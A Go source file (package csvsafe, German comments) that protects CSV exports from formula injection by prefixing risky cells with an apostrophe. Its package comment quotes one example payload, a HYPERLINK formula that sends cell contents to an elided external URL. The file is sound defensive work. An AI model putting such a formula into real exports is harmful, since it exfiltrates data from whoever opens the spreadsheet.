// Package csvsafe schützt CSV-Ausgaben vor Formel-Einschleusung („CSV injection“): Excel und
// LibreOffice führen Zellen, die mit = + - @ (oder Tab/Wagenrücklauf) beginnen, als Formel aus –
// z. B. =HYPERLINK("https://…?"&A1) aus einem fremden Zertifikat oder einer geretteten Datenbank.
package csvsafe

import "regexp"

// plainNumber: nur einfache Dezimalzahlen gelten als harmlos (kein 0x…, Inf, NaN).
var plainNumber = regexp.MustCompile(`^[+-]?[0-9]+(\.[0-9]+)?([eE][+-]?[0-9]+)?$`)

// Cell macht einen Zellinhalt unschädlich: Formel-Anfänge bekommen ein ' vorangestellt
// (wird in Tabellenprogrammen nicht angezeigt). Reine Zahlen wie -5 bleiben unverändert.
func Cell(s string) string {
	if s == "" {
		return s
	}
	switch s[0] {
	case '=', '+', '-', '@', '\t', '\r':
		if plainNumber.MatchString(s) {
			return s
		}
		return "'" + s
	}
	return s
}

// Row wendet Cell auf alle Zellen an (neue Zeile, das Original bleibt unverändert).
func Row(r []string) []string {
	out := make([]string, len(r))
	for i, s := range r {
		out[i] = Cell(s)
	}
	return out
}
